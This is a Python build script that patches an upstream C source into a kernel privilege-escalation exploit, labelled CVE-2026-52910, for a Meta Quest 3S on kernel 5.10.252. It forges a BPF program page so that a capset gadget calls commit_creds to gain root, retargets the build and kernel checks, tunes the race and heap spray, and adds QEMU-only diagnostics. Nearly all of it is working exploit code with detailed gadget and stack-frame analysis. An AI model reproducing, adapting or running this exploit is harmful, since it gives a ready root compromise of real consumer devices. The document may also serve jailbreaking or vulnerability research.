#!/usr/bin/env python3
# SPDX-License-Identifier: MIT
"""Generate exploit/kn_52910_quest3s.c from the upstream PR21 source.

Upstream: mlsplays/ROOTBEER-Lantern PR #21, branch
byteful0xFF:freebuff/41ce284b7a1c330a82339a7c
(file timer_clean.c, kept at refs/pr21_timer_clean.c).

Changes for Quest 3S build 4183210031400610 / kernel 5.10.252-ge3ce31dc3774:
  1. Target gate accepts the new kernel and build string.
  2. Fake page: cred.uid / bpf_prog.type is 1 (SOCKET_FILTER), not 21.
     Type 21 is BPF_PROG_TYPE_SK_REUSEPORT: reuseport_select_sock then calls
     bpf_run_sk_reuseport() where x20 is the hash, so the capset gadget
     would call commit_creds(hash).  Type 1 takes the generic path through
     bpf_prog_run_save_cb.59604, where x20 = prog.  Win check is uid 1.
  3. Comments corrected to match the vmlinux disassembly.
  4. KN_QEMU_TEST compile option allows the QEMU boot test to bypass the
     Android property check (the kernel uname check still applies).
"""
import pathlib
import sys

ROOT = pathlib.Path(__file__).resolve().parents[1]
SRC = ROOT / "refs" / "pr21_timer_clean.c"
DST = ROOT / "exploit" / "kn_52910_quest3s.c"

src = SRC.read_text(encoding="utf-8-sig")


def rep(old, new, count=1):
    global src
    n = src.count(old)
    if n != count:
        raise SystemExit(f"expected {count} match(es), got {n}: {old[:90]!r}")
    src = src.replace(old, new)


rep(
    '#define TARGET_KERNEL_NEW "5.10.252-g3da587732ff5"\n'
    '#define TARGET_BUILD_NEW  "4183210024500610"',
    r'''/* Quest 3S build 4183210031400610 (security patch 2026-10-09):
 * kernel 5.10.252-ge3ce31dc3774.  All addresses below were re-verified
 * against the vmlinux reconstructed from that OTA. */
#define TARGET_KERNEL_NEW "5.10.252-ge3ce31dc3774"
#define TARGET_BUILD_NEW  "4183210031400610"''',
)

rep(
    r'''    if (__system_property_get("ro.product.device", dev) <= 0 || !dev[0]) {
        logf("[-] TARGET_MISMATCH: cannot read ro.product.device; "
             "refusing to run\n");
        return -1;
    }''',
    r'''    if (__system_property_get("ro.product.device", dev) <= 0 || !dev[0]) {
#ifdef KN_QEMU_TEST
        const char *td = getenv("KN_TEST_DEVICE");
        if (td)
            snprintf(dev, sizeof(dev), "%s", td);
#endif
        if (!dev[0]) {
            logf("[-] TARGET_MISMATCH: cannot read ro.product.device; "
                 "refusing to run\n");
            return -1;
        }
    }''',
)

rep(
    r'''    } else if (strcmp(build, TARGET_BUILD) &&
               strcmp(build, TARGET_BUILD_ALT)) {''',
    r'''    } else if (
#if defined(TARGET_PANTHER)
               g_knew && !strcmp(build, TARGET_BUILD_NEW)
#else
               0
#endif
               ) {
        logf("[i] os build=%s is the current reference; continuing\n",
             build);
    } else if (strcmp(build, TARGET_BUILD) &&
               strcmp(build, TARGET_BUILD_ALT)) {''',
)

rep('g_knew ? " (2450 / 3da5877 profile)" :', 'g_knew ? " (3140 / ge3ce31 profile)" :')

rep(
    r''' * bpf_func is __do_sys_capset+0x1f0, i.e. the `mov x0,x20; bl
 * commit_creds` pair right before capset's own epilogue.  That epilogue
 * has frame size 0x70 (same as bpf_prog_run_save_cb.59604), checks the
 * canary at [x29-8] (same slot because both set x29 = sp+0x30), pops the
 * shadow-call-stack return address and returns to the instruction after
 * the `blr x8` in reuseport_select_sock with x0 = 0 (socket index 0).
 * The one side effect is that bpf_prog_run_save_cb.59604's preempt_enable()
 * is skipped: preempt_count stays at 1, which the scheduler treats as the
 * normal PREEMPT_DISABLE_OFFSET state (in_atomic_preempt_off() is false),
 * so scheduling keeps working while the task stays non-preemptible.''',
    r''' * bpf_func is __do_sys_capset+0x1f0, i.e. the `mov x0,x20; bl
 * commit_creds` pair right before capset's own epilogue.
 *
 * Frame check against the vmlinux of 4183210031400610:
 *   bpf_prog_run_save_cb.59604  0xffffffc008f65b7c
 *     paciasp; sub sp,#0x70; stp x29,x30,[sp,#0x30]; x29=sp+0x30;
 *     str x23,[sp,#0x40]; stp x22,x21,[sp,#0x50]; stp x20,x19,[sp,#0x60]
 *     ... x20 = prog; ldr x8,[x20,#0x30]; blr x8
 *   so the live x29 is entry_sp-0x40 and the canary lives at x29-8.
 *   __do_sys_capset's epilogue (0xffffffc0081dbe2c) does:
 *     ldur x9,[x29,#-8]; compare; ldp x20,x19,[sp,#0x60];
 *     ldp x22,x21,[sp,#0x50]; ldp x29,x30,[sp,#0x40];
 *     ldr x30,[x18],#-8; add sp,#0x70; autiasp; ret
 *   The canary slot and the x20/x19/x22/x21 slots match.  The x29/x30
 *   pop at [sp,#0x40] lands on bpf_prog_run_save_cb's saved x23 (the prog
 *   pointer), so x29 is clobbered; x30 is replaced by the shadow-call-stack
 *   return address.  reuseport_select_sock uses x29 only as a frame marker
 *   and never reads [x29] after the call (0xffffffc008f65abc..0x5b68),
 *   then restores x29 in its own epilogue.  The SCS pop returns to the
 *   instruction after `bl bpf_prog_run_save_cb.59604` (0xffffffc008f65abc)
 *   with w0 = 0, so socket index 0 is selected.
 *
 * IMPORTANT type value: reuseport_select_sock compares prog->type at +4
 * with BPF_PROG_TYPE_SK_REUSEPORT (21).  That branch calls
 * bpf_run_sk_reuseport(reuse, sk, prog, skb, hash), where x20 is the hash
 * and blr x8 calls bpf_func(ctx, prog+0x38); the capset gadget would then
 * call commit_creds(hash).  The forged type must therefore be 1
 * (BPF_PROG_TYPE_SOCKET_FILTER), which also makes cred.uid = 1.  Both the
 * real cBPF prog and the fake page then take the generic path at
 * 0xffffffc008f65a30 -> bpf_prog_run_save_cb.59604, where x20 = prog.
 * kn_main detects the win with getuid() == 1 and then setuid(0).
 *
 * The one side effect is that bpf_prog_run_save_cb.59604's preempt_enable()
 * is skipped: preempt_count stays at 1, so the task stays non-preemptible
 * while scheduling still works (explicit sleeps and the syscall return path
 * are unaffected).''',
)

rep(
    r'''    *(uint32_t *)(kn_fake + 0x00) = 0x7ff7ffffu; /* usage; bit19 (cb_access) = 0 */
    *(uint32_t *)(kn_fake + 0x04) = 0x15u;       /* uid == type == SOCKET_FILTER */''',
    r'''    *(uint32_t *)(kn_fake + 0x00) = 0x7ff7ffffu; /* usage; bit19 (cb_access) = 0 */
    *(uint32_t *)(kn_fake + 0x04) = 1u;          /* uid == type == SOCKET_FILTER (not 21/SK_REUSEPORT) */''',
)

rep(
    r'''        if (getuid() == 21) {
            logf("[+] CVE-2026-52910 won after %lu rounds (timer=%ldns)\n",
                 iter, timer_ns);''',
    r'''        if (getuid() == 1) {
            logf("[+] CVE-2026-52910 won after %lu rounds (timer=%ldns)\n",
                 iter, timer_ns);''',
)

# --- QEMU test diagnostics (compiled only with -DKN_QEMU_TEST) ---
rep(
    r'''        if (timer_create(CLOCK_MONOTONIC, &ev, &t) == 0)
            timer_delete(t);''',
    r'''        if (timer_create(CLOCK_MONOTONIC, &ev, &t) == 0)
            timer_delete(t);
#ifdef KN_QEMU_TEST
        else if (g_tgen_diag < 3) {
            g_tgen_diag++;
            logf("[diag] timer_create failed errno=%d\n", errno);
        }
#endif''',
)
rep(
    'static void gen_timers(void)\n{',
    'static void gen_timers(void)\n{\n#ifdef KN_QEMU_TEST\n    extern int g_tgen_diag;\n#endif',
)
rep(
    'static unsigned u32(const unsigned char *b, size_t o)\n',
    '#ifdef KN_QEMU_TEST\nstatic int g_tgen_diag;\n#endif\n\nstatic unsigned u32(const unsigned char *b, size_t o)\n',
)
rep(
    r'''        n = read_cpu(g_cpu, buf, 16UL << 20);
        g_ev_kmem_alloc = n > 0 ? find_timer_type(buf, (size_t)n) : 0;''',
    r'''        n = read_cpu(g_cpu, buf, 16UL << 20);
#ifdef KN_QEMU_TEST
        logf("[diag] timer probe=%d read=%ld\n", probe, n);
#endif
        g_ev_kmem_alloc = n > 0 ? find_timer_type(buf, (size_t)n) : 0;''',
)

rep(
    r'''    memset(pkt, 0, sizeof(pkt));
    timer_ns = tmin - tstep;''',
    r'''    memset(pkt, 0, sizeof(pkt));
#ifdef KN_QEMU_TEST
    {
        struct timespec d0, d1;
        unsigned long long dsum = 0, dmin = ~0ULL, dmax = 0;

        for (int di = 0; di < 32; di++) {
            unsigned long long dv;

            clock_gettime(CLOCK_MONOTONIC, &d0);
            (void)send(send_fd, pkt, sizeof(pkt), MSG_DONTWAIT | MSG_NOSIGNAL);
            clock_gettime(CLOCK_MONOTONIC, &d1);
            dv = (unsigned long long)(d1.tv_sec - d0.tv_sec) * 1000000000ULL +
                 (unsigned long long)(d1.tv_nsec - d0.tv_nsec);
            dsum += dv;
            if (dv < dmin) dmin = dv;
            if (dv > dmax) dmax = dv;
        }
        logf("[diag] send ns avg=%llu min=%llu max=%llu\n",
             dsum / 32, dmin, dmax);
    }
#endif
    timer_ns = tmin - tstep;''',
)

rep(
    r'''#define KN_DUP      128
#define KN_EPOLL    48''',
    r'''#ifdef KN_QEMU_TEST
/* TCG makes the worker's setsockopt pair take ~20 ms; stretch the timerfd
 * epoll storm so the CPU0 stall outlasts it.  Production build keeps the
 * upstream 128/48 values. */
#define KN_DUP      256
#define KN_EPOLL    256
#else
#define KN_DUP      128
#define KN_EPOLL    48
#endif''',
)

rep(
    r'''    if (kn_setup_storm() != 0) {
        logf("[-] timer/epoll storm setup failed errno=%d\n", errno);
        return 1;
    }''',
    r'''    if (kn_setup_storm() != 0) {
        logf("[-] timer/epoll storm setup failed errno=%d\n", errno);
        return 1;
    }
#ifdef KN_QEMU_TEST
    {
        struct itimerspec dit;
        unsigned long long t_end, prev, maxgap = 0;

        memset(&dit, 0, sizeof(dit));
        dit.it_value.tv_nsec = 2000000; /* 2 ms */
        timerfd_settime(kn_timer, 0, &dit, NULL);
        prev = kn_now_ns();
        t_end = prev + 400000000ULL; /* sample for 400 ms */
        while (kn_now_ns() < t_end) {
            unsigned long long nw = kn_now_ns();

            if (nw - prev > maxgap)
                maxgap = nw - prev;
            prev = nw;
        }
        memset(&dit, 0, sizeof(dit));
        timerfd_settime(kn_timer, 0, &dit, NULL);
        logf("[diag] storm max_gap_ns=%llu\n", maxgap);
    }
#endif''',
)

rep(
    r'''        w = alt ? &kn_pb : &kn_pa;
        setsockopt(kn_wake, SOL_SOCKET, KN_SOL_CBPF, w, sizeof(*w));
        r = alt ? &kn_pa : &kn_pb;
        alt = !alt;''',
    r'''#ifdef KN_QEMU_TEST
        unsigned long long tw0 = kn_now_ns(), tw1 = 0;
#endif
        w = alt ? &kn_pb : &kn_pa;
        setsockopt(kn_wake, SOL_SOCKET, KN_SOL_CBPF, w, sizeof(*w));
        r = alt ? &kn_pa : &kn_pb;
        alt = !alt;''',
)
rep(
    r'''        while (cursor < KN_PIPES) {
            sched_yield();
            for (int b = 0; b < KN_BATCH && cursor < KN_PIPES; b++, cursor++) {
                if (write(kn_pipes[cursor][1], kn_fake, PAGE) != (ssize_t)PAGE)
                    break;
            }
        }

        pthread_barrier_wait(&kn_bar);''',
    r'''        while (cursor < KN_PIPES) {
            sched_yield();
            for (int b = 0; b < KN_BATCH && cursor < KN_PIPES; b++, cursor++) {
                if (write(kn_pipes[cursor][1], kn_fake, PAGE) != (ssize_t)PAGE)
                    break;
            }
        }
#ifdef KN_QEMU_TEST
        if (round <= 200)
            logf("[diag] worker round=%lu so_ns=%llu spray_ns=%llu\n",
                 round, tw1 - tw0, kn_now_ns() - tw1);
#endif

        pthread_barrier_wait(&kn_bar);''',
)
rep(
    r'''        memset(&its, 0, sizeof(its));
        its.it_value.tv_nsec = timer_ns;
        timerfd_settime(kn_timer, 0, &its, NULL);
        (void)send(send_fd, pkt, sizeof(pkt), MSG_DONTWAIT | MSG_NOSIGNAL);''',
    r'''        memset(&its, 0, sizeof(its));
        its.it_value.tv_nsec = timer_ns;
        timerfd_settime(kn_timer, 0, &its, NULL);
#ifdef KN_QEMU_TEST
        {
            unsigned long long tr0 = kn_now_ns();

            (void)send(send_fd, pkt, sizeof(pkt), MSG_DONTWAIT | MSG_NOSIGNAL);
            if (iter < 200)
                logf("[diag] race iter=%lu timer=%ld send_ns=%llu\n",
                     iter, timer_ns, kn_now_ns() - tr0);
        }
#else
        (void)send(send_fd, pkt, sizeof(pkt), MSG_DONTWAIT | MSG_NOSIGNAL);
#endif''',
)

# QEMU test only: move the dummy kn_wake swap out of the critical window so
# the victim setsockopt (alloc + swap + free) fits inside the TCG stall.
rep(
    r'''#ifdef KN_QEMU_TEST
        unsigned long long tw0 = kn_now_ns(), tw1 = 0;
#endif
        w = alt ? &kn_pb : &kn_pa;
        setsockopt(kn_wake, SOL_SOCKET, KN_SOL_CBPF, w, sizeof(*w));
        r = alt ? &kn_pa : &kn_pb;
        alt = !alt;''',
    r'''#ifdef KN_QEMU_TEST
        unsigned long long tw0 = kn_now_ns(), tw1 = 0;
#else
        w = alt ? &kn_pb : &kn_pa;
        setsockopt(kn_wake, SOL_SOCKET, KN_SOL_CBPF, w, sizeof(*w));
#endif
        r = alt ? &kn_pa : &kn_pb;
        alt = !alt;''',
)
rep(
    r'''            if (pipe(kn_pipes[i])) {
                kn_pipes[i][0] = kn_pipes[i][1] = -1;
            }
        }
        pthread_barrier_wait(&kn_bar);
    }
    return NULL;''',
    r'''            if (pipe(kn_pipes[i])) {
                kn_pipes[i][0] = kn_pipes[i][1] = -1;
            }
        }
#ifdef KN_QEMU_TEST
        w = alt ? &kn_pb : &kn_pa;
        setsockopt(kn_wake, SOL_SOCKET, KN_SOL_CBPF, w, sizeof(*w));
#endif
        pthread_barrier_wait(&kn_bar);
    }
    return NULL;''',
)

# --- QEMU test only: detach variant (no JIT/TLB flush inside the stall) ---
# TCG serialises broadcast TLB invalidations: the worker's setsockopt(replace)
# JITs a new program and its set_memory_ro() waits for stalled CPU0, so the
# old program cannot be freed during the stall.  SO_DETACH_REUSEPORT_BPF (68)
# only swaps reuse->prog to NULL and calls sk_reuseport_prog_free(), with no
# allocation and no TLB flush.  Main reattaches a program before each round.
rep(
    r'''        if (setsockopt(kn_socks[0], SOL_SOCKET, KN_SOL_CBPF, r, sizeof(*r))) {
            logf("[-] REUSEPORT_CBPF replace failed errno=%d\n", errno);
            atomic_store(&kn_stop, 1);
            break;
        }''',
    r'''#ifdef KN_QEMU_TEST
        {
            int zero = 0;

            (void)r;
            if (setsockopt(kn_socks[0], SOL_SOCKET, 68 /*SO_DETACH_REUSEPORT_BPF*/,
                           &zero, sizeof(zero))) {
                logf("[-] REUSEPORT detach failed errno=%d\n", errno);
                atomic_store(&kn_stop, 1);
                break;
            }
        }
        /* let the bpf_prog_free workqueue run on this CPU before spraying */
        usleep(2000);
#else
        if (setsockopt(kn_socks[0], SOL_SOCKET, KN_SOL_CBPF, r, sizeof(*r))) {
            logf("[-] REUSEPORT_CBPF replace failed errno=%d\n", errno);
            atomic_store(&kn_stop, 1);
            break;
        }
#endif''',
)
rep(
    r'''        for (int w = 0; w < 5; w++)
            (void)send(send_fd, pkt, sizeof(pkt), MSG_DONTWAIT | MSG_NOSIGNAL);

        pthread_barrier_wait(&kn_bar);''',
    r'''#ifdef KN_QEMU_TEST
        if (setsockopt(kn_socks[0], SOL_SOCKET, KN_SOL_CBPF, &kn_pa, sizeof(kn_pa))) {
            logf("[-] REUSEPORT reattach failed errno=%d\n", errno);
            break;
        }
#endif
        for (int w = 0; w < 5; w++)
            (void)send(send_fd, pkt, sizeof(pkt), MSG_DONTWAIT | MSG_NOSIGNAL);

        pthread_barrier_wait(&kn_bar);''',
)

# QEMU test only: timestamp the start of the pipe spray (after the detach)
rep(
    r'''        }
#endif

        while (cursor < KN_PIPES) {''',
    r'''        }
#endif
#ifdef KN_QEMU_TEST
        tw1 = kn_now_ns();
#endif

        while (cursor < KN_PIPES) {''',
)

DST.write_text(src, encoding="utf-8")
print(f"wrote {DST} ({len(src)} bytes)")
